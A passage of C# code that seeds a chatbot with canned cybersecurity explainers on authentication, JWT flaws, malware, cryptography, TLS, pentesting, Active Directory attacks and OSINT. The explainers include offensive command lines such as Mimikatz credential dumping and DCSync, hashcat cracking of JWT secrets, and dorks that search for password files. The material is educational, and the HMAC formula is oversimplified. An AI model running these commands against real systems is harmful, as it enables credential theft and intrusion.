                    "• Content Security Policy (CSP): Tell browser which scripts are allowed to run.\n" +
                    "  Content-Security-Policy: script-src 'self' https://trusted.cdn.com\n" +
                    "  Blocks inline scripts and untrusted external scripts.\n" +
                    "• HttpOnly cookie flag: Prevents cookie theft via XSS.\n" +
                    "• Sanitization libraries: DOMPurify (JavaScript), HtmlSanitizer (.NET).\n" +
                    "• Context-aware encoding: Different encoding for HTML, JS, URL, CSS contexts.\n" +
                    "• Input validation: Whitelist. But NEVER rely on this alone.");

                ai.TrainAI("authentication attacks session management JWT OAuth",
                    "Authentication security — how login systems fail and how to secure them:\n\n" +
                    "PASSWORD ATTACKS:\n" +
                    "• Brute Force: Try every combination. Only works against weak passwords.\n" +
                    "• Dictionary Attack: Try common words, leaked passwords.\n" +
                    "• Credential Stuffing: Use leaked username/password pairs from other breaches.\n" +
                    "  Most successful attack today — people reuse passwords everywhere.\n" +
                    "• Password Spraying: One common password against many accounts.\n" +
                    "  Avoids lockouts triggered by many attempts against one account.\n" +
                    "• Tools: Hydra, Medusa, Burp Suite Intruder, spray.sh.\n\n" +
                    "PASSWORD STORAGE:\n" +
                    "• NEVER: Plaintext, reversible encryption.\n" +
                    "• BAD: MD5, SHA1, SHA256 (fast = easy to brute force).\n" +
                    "• GOOD: bcrypt (cost factor 10-12+), Argon2id (recommended), scrypt.\n" +
                    "  These are slow by design — make brute force expensive.\n" +
                    "• Salting: Add unique random value per user before hashing.\n" +
                    "  Prevents rainbow table attacks. Modern algorithms (bcrypt/Argon2) salt automatically.\n\n" +
                    "SESSION MANAGEMENT:\n" +
                    "• Session ID: Should be random, long (128 bits+), unpredictable.\n" +
                    "• Transmission: HTTPS only. Set Secure flag on cookie.\n" +
                    "• Expiry: Reasonable timeout. Invalidate on logout SERVER-SIDE.\n" +
                    "• Session fixation: Attacker sets known session ID, victim authenticates, attacker reuses.\n" +
                    "  Fix: Regenerate session ID on privilege change (login, logout).\n" +
                    "• Cookie flags: Secure (HTTPS only), HttpOnly (no JS access), SameSite (CSRF protection).\n\n" +
                    "JWT (JSON Web Tokens):\n" +
                    "• Structure: header.payload.signature (base64url encoded)\n" +
                    "• Header: {alg: 'HS256', typ: 'JWT'}\n" +
                    "• Payload: {sub: '123', role: 'user', exp: 1234567890}\n" +
                    "• Signature: HMAC-SHA256(header+payload, secret)\n\n" +
                    "JWT VULNERABILITIES:\n" +
                    "• alg:none attack: Set algorithm to 'none', signature not verified. Server accepts forged tokens.\n" +
                    "  Fix: Reject tokens with alg:none. Explicitly specify expected algorithm.\n" +
                    "• RS256 → HS256 confusion: If server accepts both, attacker switches to HS256.\n" +
                    "  Server uses RSA public key as HMAC secret — attacker knows the public key.\n" +
                    "  Fix: Don't support algorithm switching. Pin expected algorithm.\n" +
                    "• Weak secret: If HS256 secret is weak, offline brute force possible.\n" +
                    "  hashcat -a 0 -m 16500 jwt.txt wordlist.txt\n" +
                    "• Sensitive data in payload: Payload is base64 ENCODED not encrypted. Anyone can decode it.\n" +
                    "• No expiry check: Expired tokens accepted.\n\n" +
                    "MULTI-FACTOR AUTHENTICATION (MFA):\n" +
                    "• Something you know (password) + something you have (phone/key) + something you are (biometric).\n" +
                    "• TOTP: Time-based One-Time Password. Google Auth, Authy. 30-second rotating codes.\n" +
                    "  Vulnerable to real-time phishing (attacker relays code immediately).\n" +
                    "• FIDO2/WebAuthn: Hardware key (YubiKey) or platform authenticator.\n" +
                    "  Phishing-resistant: Bound to origin. Even real-time phish can't capture it.\n" +
                    "  Best MFA available.\n" +
                    "• SMS OTP: Weakest. SIM swap, SS7 attacks, malware intercept.\n" +
                    "  Better than nothing. Don't rely on it alone.\n\n" +
                    "OAUTH 2.0 SECURITY:\n" +
                    "• Authorization framework, not authentication (OIDC adds authentication layer).\n" +
                    "• Vulnerabilities: CSRF in auth flow, open redirect in redirect_uri, token leakage.\n" +
                    "• State parameter: Prevent CSRF in OAuth flow.\n" +
                    "• PKCE (Proof Key for Code Exchange): For public clients (mobile, SPA).\n" +
                    "• Never store access tokens in localStorage — XSS accessible.\n" +
                    "  Use httpOnly cookies or memory only.");

                // ════════════════════════════════════════════════════════════════
                // ── SECTION 3: MALWARE & REVERSE ENGINEERING ──────────────────────
                // ════════════════════════════════════════════════════════════════

                ai.TrainAI("malware types how malware works analysis",
                    "Malware — comprehensive overview for defenders:\n\n" +
                    "MALWARE TYPES:\n\n" +
                    "Virus:\n" +
                    "• Attaches to legitimate files. Spreads when infected file is executed.\n" +
                    "• Self-replicates. May have payload (delete files, encrypt, etc.).\n" +
                    "• Less common today — more sophisticated techniques preferred.\n\n" +
                    "Worm:\n" +
                    "• Self-replicates and spreads across networks WITHOUT user interaction.\n" +
                    "• Exploits vulnerabilities to spread. Can saturate network bandwidth.\n" +
                    "• Famous: WannaCry (2017, EternalBlue exploit), Conficker, CodeRed, Slammer.\n\n" +
                    "Trojan:\n" +
                    "• Disguised as legitimate software. User installs willingly.\n" +
                    "• Remote Access Trojan (RAT): Full remote control for attacker.\n" +
                    "  Examples: NjRAT, AsyncRAT, Cobalt Strike Beacon.\n" +
                    "• Banker Trojan: Targets financial credentials. Examples: TrickBot, Emotet.\n\n" +
                    "Ransomware:\n" +
                    "• Encrypts victim's files. Demands payment for decryption key.\n" +
                    "• Modern ransomware = sophisticated criminal enterprises.\n" +
                    "• Double extortion: Encrypt + threaten to publish stolen data.\n" +
                    "• Major groups: LockBit, BlackCat/ALPHV, Clop, Royal, Black Basta.\n" +
                    "• Average ransom demand: $500K to millions. Average downtime: 21 days.\n" +
                    "• Total ransomware payments 2023: $1.1 billion (Chainalysis data).\n\n" +
                    "Rootkit:\n" +
                    "• Hides malware at deep OS level. Very hard to detect.\n" +
                    "• Kernel rootkits: Ring 0 — highest privilege. Modify OS kernel.\n" +
                    "• Bootkit: Infects Master Boot Record or UEFI. Persists through reinstall.\n" +
                    "• Examples: Sony BMG rootkit, Azazel, Necurs.\n\n" +
                    "Spyware/Stalkerware:\n" +
                    "• Monitor victim's activity. Keyloggers, screenshot capture, location tracking.\n" +
                    "• Stalkerware: Specifically for tracking intimate partners without consent.\n" +
                    "• Commercial spyware: Pegasus (NSO Group) — state-level mobile spyware.\n\n" +
                    "Adware:\n" +
                    "• Display unwanted advertising. Often bundled with free software.\n" +
                    "• Can be gateway for more malicious payloads.\n\n" +
                    "Cryptominer:\n" +
                    "• Uses victim's CPU/GPU to mine cryptocurrency.\n" +
                    "• Slow device, high CPU, high electricity bill are symptoms.\n" +
                    "• Cryptojacking: In-browser mining via JavaScript.\n\n" +
                    "Botnet:\n" +
                    "• Network of compromised devices controlled by C2 server.\n" +
                    "• Used for: DDoS, spam, credential stuffing, cryptomining, ransomware delivery.\n" +
                    "• C2 communication: HTTP, HTTPS, DNS (DNS is stealthy), P2P, Telegram.\n\n" +
                    "DELIVERY MECHANISMS:\n" +
                    "• Phishing email with attachment (Office macros, PDF, ISO).\n" +
                    "• Drive-by download: Visiting compromised website (exploit kit).\n" +
                    "• Malvertising: Malicious advertising on legitimate sites.\n" +
                    "• USB drop attacks: Physical USB left in parking lot.\n" +
                    "• Supply chain: Compromised software update (SolarWinds, XZ Utils).\n" +
                    "• Software vulnerability exploitation.\n\n" +
                    "PERSISTENCE MECHANISMS:\n" +
                    "• Registry Run keys (Windows): HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\n" +
                    "• Scheduled tasks.\n" +
                    "• Services.\n" +
                    "• Startup folder.\n" +
                    "• DLL hijacking: Place malicious DLL where legitimate app searches first.\n" +
                    "• Living-off-the-land (LOL): Use legitimate Windows tools (PowerShell, WMI, certutil).\n" +
                    "  Harder to detect — no malicious binaries dropped.");

                ai.TrainAI("malware analysis techniques dynamic static reverse engineering",
                    "Malware analysis — how to analyze suspicious files:\n\n" +
                    "ANALYSIS ENVIRONMENT:\n" +
                    "• NEVER analyze malware on a real production machine.\n" +
                    "• Use isolated VM: REMnux, FlareVM, Kali.\n" +
                    "• Snapshot before analysis. Revert after.\n" +
                    "• Network: Isolated. FakeNet-NG or INetSim to simulate internet.\n" +
                    "• Physical isolation: Some malware detects VMs and changes behavior.\n" +
                    "  Hardware sandbox: Cuckoo, CAPEv2.\n\n" +
                    "STATIC ANALYSIS (Without Running):\n" +
                    "1. File identification:\n" +
                    "   • file command: Identify file type from magic bytes (not extension).\n" +
                    "   • PEiD, Detect-It-Easy (DIE): Detect packers, compilers, language.\n" +
                    "   • Hashes: MD5, SHA-256, SHA-1 for VirusTotal lookup.\n" +
                    "2. String analysis:\n" +
                    "   • strings command: Extract ASCII/Unicode strings.\n" +
                    "   • Find: IP addresses, domains, file paths, registry keys, error messages, function names.\n" +
                    "   • FLOSS: FireEye Labs Obfuscated String Solver — extracts obfuscated strings.\n" +
                    "3. PE (Portable Executable) analysis:\n" +
                    "   • PE headers: Entry point, sections, imports, exports.\n" +
                    "   • Imports: What Windows APIs it calls. LoadLibrary/GetProcAddress → dynamic importing (suspicious).\n" +
                    "   • Packed: Compressed sections, few imports, high entropy sections.\n" +
                    "   • Tools: PEview, CFF Explorer, PE-bear, Pestudio.\n" +
                    "4. Disassembly:\n" +
                    "   • Convert machine code to assembly. IDA Pro (industry standard), Ghidra (free, NSA).\n" +
                    "   • Identify functions, control flow, algorithms.\n" +
                    "   • Time-consuming but most thorough.\n\n" +
                    "DYNAMIC ANALYSIS (Running It):\n" +
                    "1. Behavioral monitoring:\n" +
                    "   • Process: Process Monitor, Process Hacker.\n" +
                    "   • Registry: Watch for persistence mechanisms added.\n" +
                    "   • Files: What files created/modified/deleted.\n" +
                    "   • Network: Wireshark to capture C2 communication.\n" +
                    "2. Automated sandboxes:\n" +
                    "   • VirusTotal: Upload hash or file. 70+ AV engines + behavioral analysis.\n" +
                    "   • Any.run: Interactive sandbox. Watch malware run in real-time.\n" +
                    "   • Hybrid Analysis, Joe Sandbox: Detailed behavioral reports.\n" +
                    "   • Cuckoo Sandbox: Self-hosted open source.\n" +
                    "3. Debugging:\n" +
                    "   • x64dbg/x32dbg: Dynamic debugger. Step through code as it executes.\n" +
                    "   • OllyDbg: Classic 32-bit debugger.\n" +
                    "   • WinDbg: Kernel-level debugging.\n\n" +
                    "CODE ANALYSIS:\n" +
                    "• Decompilers: Convert binary back to high-level code.\n" +
                    "  Ghidra: Free, powerful, NSA-developed.\n" +
                    "  IDA Pro + Hex-Rays: Best decompiler, very expensive.\n" +
                    "  Binary Ninja: Modern, good API for automation.\n" +
                    "• Identifying crypto: RC4, AES, XOR in disassembly.\n" +
                    "• Identifying packing/obfuscation.\n\n" +
                    "YARA RULES:\n" +
                    "• Pattern-matching rules to identify malware families.\n" +
                    "• Rule: String patterns + conditions.\n" +
                    "  rule Ransomware_WannaCry {\n" +
                    "    strings: $a = 'WannaCry' $b = '.onion'\n" +
                    "    condition: $a and $b }\n" +
                    "• Large rule repositories: GitHub, VirusTotal, Malpedia.");

                // ════════════════════════════════════════════════════════════════
                // ── SECTION 4: CRYPTOGRAPHY ───────────────────────────────────────
                // ════════════════════════════════════════════════════════════════

                ai.TrainAI("cryptography how encryption works symmetric asymmetric",
                    "Cryptography is the foundation of all digital security:\n\n" +
                    "CORE CONCEPTS:\n" +
                    "• Plaintext: Original data.\n" +
                    "• Ciphertext: Encrypted data.\n" +
                    "• Key: Secret value used in encryption/decryption.\n" +
                    "• Encryption: Plaintext + Key → Ciphertext.\n" +
                    "• Decryption: Ciphertext + Key → Plaintext.\n\n" +
                    "SYMMETRIC ENCRYPTION (Same key for encrypt and decrypt):\n\n" +
                    "AES (Advanced Encryption Standard):\n" +
                    "• Block cipher. Block size: 128 bits. Key: 128, 192, or 256 bits.\n" +
                    "• Most widely used symmetric encryption. Hardware acceleration built into modern CPUs.\n" +
                    "• Modes of operation:\n" +
                    "  ECB (Electronic Codebook): Deterministic — same input = same output. NEVER use.\n" +
                    "    Penguin problem: Patterns visible in ciphertext.\n" +
                    "  CBC (Cipher Block Chaining): Each block XORed with previous ciphertext. Better.\n" +
                    "    Needs IV (Initialization Vector). Vulnerable to padding oracle attacks if not authenticated.\n" +
                    "  GCM (Galois/Counter Mode): Authenticated encryption. Provides confidentiality + integrity.\n" +
                    "    USE THIS. AES-256-GCM is the gold standard.\n" +
                    "  CTR (Counter): Turns block cipher into stream cipher.\n\n" +
                    "ChaCha20-Poly1305:\n" +
                    "• Stream cipher + MAC. Alternative to AES-GCM.\n" +
                    "• Faster on CPUs without AES hardware acceleration (mobile, embedded).\n" +
                    "• Used by: TLS 1.3, WireGuard, Signal Protocol.\n\n" +
                    "3DES: Triple DES. Deprecated. AES replaced it. Don't use.\n" +
                    "RC4: Stream cipher. Multiple vulnerabilities. Deprecated. Don't use.\n\n" +
                    "ASYMMETRIC ENCRYPTION (Public key + Private key pair):\n\n" +
                    "RSA (Rivest-Shamir-Adleman):\n" +
                    "• Security based on difficulty of factoring large primes.\n" +
                    "• Key sizes: 2048 bit minimum (4096 for high security). 1024 is broken.\n" +
                    "• Encrypt with public key → only private key can decrypt.\n" +
                    "• Sign with private key → anyone with public key can verify.\n" +
                    "• OAEP padding: Required. Never use PKCS#1 v1.5 padding (Bleichenbacher attacks).\n" +
                    "• Slow: Never encrypt bulk data with RSA. Use to exchange symmetric key.\n\n" +
                    "ECC (Elliptic Curve Cryptography):\n" +
                    "• Security based on elliptic curve discrete logarithm problem.\n" +
                    "• Much smaller keys for same security: 256-bit ECC ≈ 3072-bit RSA.\n" +
                    "• Curves: P-256 (NIST, widely used), P-384, Curve25519 (Bernstein, better designed),\n" +
                    "  secp256k1 (Bitcoin, Ethereum).\n" +
                    "• ECDSA: Signature scheme. Used by Bitcoin, Ethereum, TLS.\n" +
                    "• ECDH: Key exchange. Used in TLS, Signal Protocol.\n" +
                    "• Ed25519: Schnorr-based signature scheme. Fast and secure. SSH default.\n\n" +
                    "DIFFIE-HELLMAN KEY EXCHANGE:\n" +
                    "• Two parties establish shared secret over insecure channel — neither transmits the secret.\n" +
                    "• Math: Both parties have public g, p. Each has private a, b.\n" +
                    "  A = g^a mod p, B = g^b mod p. Exchange A and B.\n" +
                    "  Secret = B^a mod p = A^b mod p = g^(ab) mod p.\n" +
                    "• ECDH: DH on elliptic curves. More efficient.\n" +
                    "• Forward Secrecy: Use ephemeral (temporary) DH keys each session.\n" +
                    "  Compromise of long-term key doesn't compromise past sessions.\n\n" +
                    "HASHING:\n" +
                    "• One-way function. No decryption. Same input always same output.\n" +
                    "• Avalanche effect: Tiny input change → completely different hash.\n" +
                    "• Use cases: Password storage, integrity checking, digital signatures, blockchain.\n" +
                    "• MD5 (128 bits): Broken. Collision attacks feasible. DON'T USE for security.\n" +
                    "• SHA-1 (160 bits): Broken. Collision demonstrated. DON'T USE.\n" +
                    "• SHA-256/SHA-384/SHA-512: Secure. SHA-256 most common.\n" +
                    "• SHA-3 (Keccak): Different design family from SHA-2. Alternative if SHA-2 weaknesses found.\n" +
                    "• BLAKE2/BLAKE3: Fast, secure. Used in many modern systems.\n\n" +
                    "HMAC (Hash-based Message Authentication Code):\n" +
                    "• HMAC(key, message) = Hash(key || Hash(key || message))\n" +
                    "• Provides both integrity and authenticity.\n" +
                    "• Unlike plain hash — requires knowledge of key to forge.\n\n" +
                    "KEY DERIVATION FUNCTIONS (KDF):\n" +
                    "• PBKDF2: Iterative hashing to slow down brute force. Still somewhat fast.\n" +
                    "• bcrypt: Slow by design. Has cost factor. Still excellent for passwords.\n" +
                    "• Argon2id: Winner of Password Hashing Competition. Memory-hard. Current best practice.\n" +
                    "• scrypt: Memory-hard. Used by Litecoin, some systems.\n" +
                    "• HKDF: Key derivation from existing key material. Not for passwords.");

                ai.TrainAI("TLS HTTPS how SSL TLS works certificates PKI",
                    "TLS — the cryptographic protocol securing the internet:\n\n" +
                    "WHAT TLS PROVIDES:\n" +
                    "• Confidentiality: Data encrypted — network observer can't read.\n" +
                    "• Integrity: Data can't be modified without detection (MAC/AEAD).\n" +
                    "• Authentication: Verify you're connected to the real server (certificates).\n\n" +
                    "TLS HANDSHAKE (TLS 1.3 — simplified):\n" +
                    "1. Client Hello: Send supported cipher suites, TLS version, random value.\n" +
                    "2. Server Hello: Select cipher suite, send certificate, key share (ECDH).\n" +
                    "3. Both derive shared secret from ECDH key shares.\n" +
                    "4. Finished messages exchanged (authenticated and encrypted).\n" +
                    "5. Application data flows encrypted.\n\n" +
                    "TLS 1.3 IMPROVEMENTS over TLS 1.2:\n" +
                    "• Removed insecure algorithms: RC4, MD5, SHA-1, RSA key exchange, DES, 3DES.\n" +
                    "• Mandatory forward secrecy: Only ECDHE key exchange.\n" +
                    "• 1-RTT handshake (vs 2-RTT in 1.2).\n" +
                    "• 0-RTT mode: Send data on first message (session resumption). Replay attack risk.\n" +
                    "• Much smaller attack surface.\n\n" +
                    "CIPHER SUITES (TLS 1.3):\n" +
                    "• TLS_AES_256_GCM_SHA384\n" +
                    "• TLS_CHACHA20_POLY1305_SHA256\n" +
                    "• TLS_AES_128_GCM_SHA256\n\n" +
                    "X.509 CERTIFICATES:\n" +
                    "• Contains: Subject (domain), Public key, Signature by CA, Validity period.\n" +
                    "• Chain of trust: Leaf cert ← Intermediate CA ← Root CA.\n" +
                    "• Root CA: Pre-installed in OS/browser. ~150 trusted roots.\n" +
                    "• Verify: Server presents cert → client verifies chain to trusted root → checks domain.\n\n" +
                    "CERTIFICATE TYPES:\n" +
                    "• DV (Domain Validated): Prove you control the domain. Fast, free (Let's Encrypt).\n" +
                    "• OV (Organization Validated): Organization identity verified. Takes days.\n" +
                    "• EV (Extended Validation): Strict vetting. Was shown in green bar (removed by browsers).\n" +
                    "• Wildcard: *.example.com — covers all subdomains.\n" +
                    "• SAN (Subject Alternative Names): Multiple domains in one cert.\n\n" +
                    "CERTIFICATE TRANSPARENCY:\n" +
                    "• All public certs must be logged to CT logs.\n" +
                    "• Enables detection of misissued certificates.\n" +
                    "• crt.sh: Search all issued certificates for a domain.\n" +
                    "  Useful for OSINT: Discover subdomains of a target.\n\n" +
                    "COMMON TLS ATTACKS:\n" +
                    "• BEAST (Browser Exploit Against SSL/TLS): CBC attack. Mitigated in TLS 1.2+.\n" +
                    "• POODLE: SSLv3 vulnerability. Don't use SSLv3.\n" +
                    "• CRIME/BREACH: Compression side-channel. Disable TLS compression.\n" +
                    "• Heartbleed: OpenSSL memory leak. Read server memory. Major 2014 vulnerability.\n" +
                    "• Certificate pinning bypass: Mobile apps bypass pinning for traffic inspection.\n\n" +
                    "TESTING TLS CONFIG:\n" +
                    "• SSL Labs: ssllabs.com/ssltest — comprehensive TLS configuration grading.\n" +
                    "• testssl.sh: Command-line TLS testing.\n" +
                    "• Nmap: nmap --script ssl-enum-ciphers target\n\n" +
                    "BEST PRACTICES:\n" +
                    "• TLS 1.2 minimum. TLS 1.3 preferred. Disable SSL 3.0, TLS 1.0, TLS 1.1.\n" +
                    "• Only allow secure cipher suites. Forward secrecy required.\n" +
                    "• HSTS: Force HTTPS. Preload in browsers.\n" +
                    "• Certificate Transparency monitoring.\n" +
                    "• Auto-renew certificates (Let's Encrypt + certbot/ACME).");

                // ════════════════════════════════════════════════════════════════
                // ── SECTION 5: PENTESTING & RED TEAM ─────────────────────────────
                // ════════════════════════════════════════════════════════════════

                ai.TrainAI("penetration testing methodology how pentesting works phases",
                    "Penetration Testing — systematic authorized attack simulation:\n\n" +
                    "PHASES OF A PENTEST:\n\n" +
                    "1. PLANNING & RECONNAISSANCE:\n" +
                    "• Scope definition: What's in scope? IP ranges, domains, excluded systems.\n" +
                    "• Rules of Engagement: When can you test? What's off-limits?\n" +
                    "• Statement of Work / Authorization letter: LEGAL PROTECTION. Never test without it.\n" +
                    "• Passive recon: Gather info without touching target.\n" +
                    "  OSINT: LinkedIn (employee names, tech stack), Shodan, Censys, cert transparency.\n" +
                    "  DNS: nslookup, dig, dnsx, dnsrecon, amass (subdomain enumeration).\n" +
                    "  WHOIS: Registrant information.\n" +
                    "  Google dorks: site:target.com, filetype:pdf, inurl:admin\n\n" +
                    "2. SCANNING & ENUMERATION:\n" +
                    "• Network scan: nmap -sV -sC -p- target (all ports, version, default scripts)\n" +
                    "• Vulnerability scan: Nessus, OpenVAS — find known CVEs.\n" +
                    "• Web app: ffuf/gobuster (directory brute force), Nikto, OWASP ZAP, Burp Suite.\n" +
                    "• Subdomain enumeration: amass, subfinder, dnsx.\n" +
                    "• Service-specific: enum4linux (Samba/SMB), snmpwalk (SNMP), ldapsearch.\n" +
                    "• Cloud: Scout Suite, Prowler (AWS/Azure/GCP misconfigs).\n\n" +
                    "3. EXPLOITATION:\n" +
                    "• Match findings to exploits. CVE → Metasploit/manual exploit.\n" +
                    "• Metasploit Framework: use exploit/...; set payload ...; set RHOST ...; run\n" +
                    "• Web exploitation: Burp Suite Pro — intercept, modify, repeat requests.\n" +
                    "• Manual exploitation: More controlled, less noisy, better for custom apps.\n" +
                    "• Social engineering: Phishing campaigns (GoPhish framework).\n\n" +
                    "4. POST-EXPLOITATION:\n" +
                    "• Establish persistence: Ensure access survives reboot.\n" +
                    "• Privilege escalation: Local → Domain admin.\n" +
                    "• Lateral movement: Pivot to other systems in network.\n" +
                    "• Data exfiltration: Prove business impact — what data could be stolen?\n" +
                    "• Cover tracks: Clean logs (in authorized pentest context only).\n\n" +
                    "5. REPORTING:\n" +
                    "• Executive summary: Business impact. Non-technical audience.\n" +
                    "• Technical findings: Each vulnerability with details.\n" +
                    "  - Vulnerability name/CVE\n" +
                    "  - Severity (CVSS score)\n" +
                    "  - Proof of concept (screenshots, output)\n" +
                    "  - Business impact\n" +
                    "  - Remediation recommendation\n" +
                    "• Remediation tracking: Follow-up retest after fixes.\n\n" +
                    "TOOLS:\n" +
                    "• Burp Suite Pro: Web app testing. Essential.\n" +
                    "• Metasploit: Exploit framework.\n" +
                    "• Nmap: Port scanning.\n" +
                    "• Cobalt Strike: Commercial C2 framework. Industry standard red team.\n" +
                    "• BloodHound: Active Directory attack path visualization.\n" +
                    "• Impacket: Python classes for network protocols (psexec, secretsdump).\n" +
                    "• Responder: LLMNR/NBT-NS poisoning to capture Net-NTLMv2 hashes.\n" +
                    "• CrackMapExec/NetExec: Swiss army knife for SMB/AD.\n\n" +
                    "COMMON CERTIFICATIONS:\n" +
                    "• OSCP (OffSec Certified Professional): 24-hour hands-on exam. Industry gold standard.\n" +
                    "• CEH: Certified Ethical Hacker. Theory-heavy. Less respected technically.\n" +
                    "• PNPT: Practical Network Pentesting. From TCM Security. Excellent for beginners.\n" +
                    "• CRTP: Certified Red Team Professional. Active Directory focus.\n" +
                    "• HTB CPTS: HackTheBox Certified Penetration Testing Specialist.");

                ai.TrainAI("active directory attacks privilege escalation lateral movement",
                    "Active Directory is the target in most enterprise intrusions:\n\n" +
                    "WHY AD:\n" +
                    "• ~95% of Fortune 500 use Active Directory.\n" +
                    "• Compromise AD = compromise the entire Windows domain.\n" +
                    "• Domain Admin = God of the network.\n\n" +
                    "AD BASICS:\n" +
                    "• Domain: Logical group of networked objects (users, computers, groups).\n" +
                    "• Domain Controller (DC): Server running AD DS. Controls authentication.\n" +
                    "• Forest: Collection of domains. Trust relationships.\n" +
                    "• LDAP: Protocol for querying AD. Port 389 (LDAP), 636 (LDAPS).\n" +
                    "• Kerberos: Primary authentication protocol. Tickets instead of passwords.\n" +
                    "• NTLM: Older authentication. Still used. Challenge-response.\n\n" +
                    "RECONNAISSANCE:\n" +
                    "• BloodHound: Visualize AD attack paths. SharpHound collects data.\n" +
                    "  Find shortest path from any user to Domain Admin.\n" +
                    "• PowerView: PowerShell AD enumeration. Get-Domain, Get-DomainUser, Get-DomainComputer.\n" +
                    "• ADExplorer: GUI AD viewer.\n" +
                    "• ldapdomaindump: Dump all AD info via LDAP.\n\n" +
                    "COMMON ATTACKS:\n\n" +
                    "Kerberoasting:\n" +
                    "• Request Kerberos service tickets for accounts with SPNs.\n" +
                    "• Tickets encrypted with the account's NT hash.\n" +
                    "• Take ticket offline, brute force the password.\n" +
                    "• Tools: Rubeus, Impacket's GetUserSPNs.py.\n" +
                    "• Defense: Strong passwords on service accounts. Group Managed Service Accounts.\n\n" +
                    "AS-REP Roasting:\n" +
                    "• Accounts with Kerberos pre-authentication disabled.\n" +
                    "• Request AS-REP without knowing password — reply encrypted with account's key.\n" +
                    "• Brute force offline.\n" +
                    "• Defense: Require Kerberos pre-authentication for all accounts.\n\n" +
                    "Pass the Hash:\n" +
                    "• Use NTLM hash directly without knowing plaintext password.\n" +
                    "• Windows authenticates with hash — if you have hash, you can authenticate.\n" +
                    "• Tools: Mimikatz, CrackMapExec, Impacket psexec.\n" +
                    "• Defense: Protected Users group. Credential Guard. Disable NTLM where possible.\n\n" +
                    "Pass the Ticket:\n" +
                    "• Steal Kerberos tickets from memory, reuse them.\n" +
                    "• Mimikatz: sekurlsa::tickets /export\n" +
                    "  Rubeus: dump /service:krbtgt\n\n" +
                    "Golden Ticket:\n" +
                    "• Forge Kerberos tickets using the KRBTGT account hash.\n" +
                    "• KRBTGT signs all Kerberos tickets — forge anything.\n" +
                    "• Access any service as any user, including Domain Admin.\n" +
                    "• Requires KRBTGT hash (get from compromised DC).\n" +
                    "• Ticket valid for 10 years. Persists even after password changes (sort of).\n" +
                    "• Defense: KRBTGT password reset TWICE after breach. Privileged access workstations.\n\n" +
                    "Silver Ticket:\n" +
                    "• Forge service ticket for specific service using service account hash.\n" +
                    "• No need to contact DC — service validates ticket itself.\n" +
                    "• Stealthier than Golden Ticket (no DC communication).\n\n" +
                    "DCSync:\n" +
                    "• Pretend to be a Domain Controller, request AD replication.\n" +
                    "• Retrieves all password hashes from AD (including KRBTGT).\n" +
                    "• Requires: GetChanges + GetChangesAll permissions (usually DAs have this).\n" +
                    "• Mimikatz: lsadump::dcsync /domain:domain.local /user:Administrator\n\n" +
                    "CREDENTIAL DUMPING:\n" +
                    "• Mimikatz: sekurlsa::logonpasswords (dumps LSASS memory — credentials in cleartext in older Windows).\n" +
                    "• WDigest: Older auth protocol stores cleartext in LSASS on Windows 7/2008.\n" +
                    "  Disabled by default in Win8.1+. Registry: HKLM\\System\\...\\WDigest UseLogonCredential.\n" +
                    "• LSASS protection: Credential Guard (virtualization-based). PPL (Protected Process Light).\n" +
                    "• SAM database: Local account hashes. secretsdump.py, reg save.\n" +
                    "• NTDS.dit: Domain password hashes. Only on Domain Controllers.\n\n" +
                    "LATERAL MOVEMENT:\n" +
                    "• PSExec: Execute commands remotely over SMB (port 445).\n" +
                    "• WMI: wmic /node:target process call create 'cmd.exe'.\n" +
                    "• WinRM: PowerShell Remoting. Enter-PSSession. Port 5985/5986.\n" +
                    "• RDP: Remote Desktop. Usually port 3389.\n" +
                    "• DCOM: Distributed COM. Various lateral movement techniques.");

                // ════════════════════════════════════════════════════════════════
                // ── SECTION 6: OSINT ──────────────────────────────────────────────
                // ════════════════════════════════════════════════════════════════

                ai.TrainAI("OSINT open source intelligence investigation techniques",
                    "OSINT — Gathering intelligence from publicly available sources:\n\n" +
                    "CORE PRINCIPLE:\n" +
                    "• All passive. No unauthorized access. Use only public information.\n" +
                    "• Legal and ethical. Can be done without target knowing.\n" +
                    "• Used by: Investigators, journalists, penetration testers, threat intelligence.\n\n" +
                    "PEOPLE OSINT:\n" +
                    "• Search engines: Google, Bing, DuckDuckGo. Use operators.\n" +
                    "  'Name' + 'email' site:linkedin.com\n" +
                    "  'John Smith' + 'New York' + 'developer'\n" +
                    "• Social media: LinkedIn, Twitter/X, Facebook, Instagram.\n" +
                    "  Even private accounts leak info via connections, likes, metadata.\n" +
                    "• Username OSINT: Sherlock, WhatsMyName.app — find accounts across platforms.\n" +
                    "• Email OSINT: hunter.io (company emails), EmailRep.io (reputation).\n" +
                    "• Phone: NumVerify, Truecaller, reverse phone lookups.\n" +
                    "• Breached data: Have I Been Pwned (haveibeenpwned.com). DeHashed.\n\n" +
                    "DOMAIN/IP OSINT:\n" +
                    "• WHOIS: Registrant info (often privacy-protected but historical data accessible).\n" +
                    "  whois domain.com, who.is, ARIN (IP WHOIS).\n" +
                    "• DNS: nslookup, dig, host. Historical DNS: SecurityTrails, Passive Total.\n" +
                    "• Subdomain enumeration: crt.sh, amass, subfinder, dnsx.\n" +
                    "• Reverse IP: Domains on same IP. Viewdns.info, Shodan.\n" +
                    "• SPF/DKIM records: Reveal email infrastructure.\n\n" +
                    "SHODAN:\n" +
                    "• Search engine for internet-connected devices.\n" +
                    "• Find: Open webcams, industrial control systems, unprotected databases,\n" +
                    "  VPNs, routers, printers, anything with an IP.\n" +
                    "• Filters: country:, city:, port:, product:, org:, ssl.cert.subject.cn:\n" +
                    "• Example: product:'Apache httpd' country:US port:80\n" +
                    "• Great for finding exposed services of a target org.\n\n" +
                    "GOOGLE DORKS:\n" +
                    "• site:target.com — limit to specific site.\n" +
                    "• inurl:login site:target.com — find login pages.\n" +
                    "• filetype:pdf site:target.com — find PDF files.\n" +
                    "• intext:'password' filetype:txt — find password files.\n" +
                    "• intitle:'index of' — find directory listings.\n" +
                    "• cache:url — view Google's cached version.\n" +
                    "• GHDB (Google Hacking Database): ghdb.offensive-security.com\n\n" +
                    "IMAGE OSINT:\n" +
                    "• Reverse image search: Google Images, TinEye, Yandex (best for faces).\n" +
                    "• EXIF metadata: GPS coordinates, camera model, timestamp in many photos.\n" +
                    "  ExifTool: Read EXIF data. Phones often strip GPS before posting.\n" +
                    "  Social media usually strips EXIF. Raw file shares don't.\n" +
                    "• Geolocation from image: GeoGuessr skills — read signs, architecture, vegetation, vehicles.\n" +
                    "• Bellingcat techniques: Cross-reference visible landmarks with satellite imagery.\n\n" +
                    "OSINT FRAMEWORKS:\n" +
                    "• Maltego: Graphical link analysis. Connect dots between entities.\n" +
